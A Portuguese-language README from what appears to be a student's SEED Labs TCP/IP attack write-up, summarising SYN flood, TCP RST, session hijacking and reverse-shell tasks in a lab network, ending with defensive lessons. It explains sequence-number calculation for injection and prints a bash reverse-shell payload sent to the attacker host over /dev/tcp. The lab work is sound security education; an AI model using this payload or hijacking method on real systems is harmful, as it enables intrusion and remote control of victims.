# 05 · Ataques TCP/IP

**Relatório completo:** [relatorio.pdf](relatorio.pdf) · **Enunciado:** [SEED Labs – TCP/IP Attack](https://seedsecuritylabs.org/Labs_20.04/Networking/TCP_Attacks/)

Exploração da falta de autenticação no TCP: negação de serviço, encerramento e sequestro de sessões, até conseguir um shell remoto na vítima.

| Host | IP | Papel |
|------|----|-------|
| attacker | 10.9.0.1 | Atacante (modo host, vê todo o tráfego da bridge) |
| victim | 10.9.0.5 | Servidor Telnet |
| user1 / user2 | 10.9.0.6 / .7 | Clientes legítimos |

## Resultados

| Task | Ataque | Código | Resultado |
|------|--------|--------|-----------|
| 1.1 | SYN Flood em Python | [synflood.py](codigo/synflood.py) | ~0 conexões `SYN_RECV`. O Scapy é lento demais para encher a fila |
| 1.2 | SYN Flood em C (raw socket) | [synflood.c](codigo/synflood.c) | ~91 `SYN_RECV`. **Telnet legítimo recusado (DoS)** |
| 1.3 | Contramedida: `tcp_syncookies=1` | — | Conexão legítima aceita mesmo com o ataque ativo |
| 2 | TCP RST | [rst_attack.py](codigo/rst_attack.py) | Sessão Telnet derrubada com um único pacote forjado |
| 3 | Session hijacking | [hijack.py](codigo/hijack.py) | Comando `touch /tmp/HIJACKED` executado na sessão da vítima |
| 4 | Reverse shell via hijacking | [reverse_shell.py](codigo/reverse_shell.py) | Shell interativo como `seed` na vítima |

As saídas de terminal de cada task estão em [evidencias/](evidencias/).

## Como funciona o hijacking

Os números de sequência são capturados com `tcpdump`. A partir deles, o atacante calcula o próximo `seq`/`ack` esperado e injeta um segmento `PSH+ACK` como se fosse o cliente:

```
inject_seq = ISN_cliente  + bytes enviados pelo cliente
inject_ack = ISN_servidor + bytes enviados pelo servidor
```

No reverse shell, o payload injetado é:

```bash
/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

## Scripts auxiliares

- [calc.py](codigo/calc.py) lê a captura do tcpdump, extrai porta, `seq` e `ack` e atualiza o script de ataque automaticamente.
- [telnet_session.py](codigo/telnet_session.py), [user1_session.py](codigo/user1_session.py) e [session_t4.py](codigo/session_t4.py) simulam o usuário legítimo fazendo login via Telnet, para que o ataque seja reproduzível.

> Os valores de `seq`/`ack`/porta dentro dos scripts são os da última sessão capturada e mudam a cada execução.

## Lições

- O TCP não garante autenticidade nem integridade: quem consegue observar a conexão consegue derrubá-la ou injetar dados nela.
- SYN Cookies resolvem o SYN Flood sem guardar estado. Para RST e hijacking, a solução estrutural é criptografia e autenticação (SSH/TLS), junto com filtragem anti-spoofing (BCP 38).
- O ataque em C foi muito mais eficaz que o em Python, porque em DoS volumétrico a taxa de envio é o que decide.
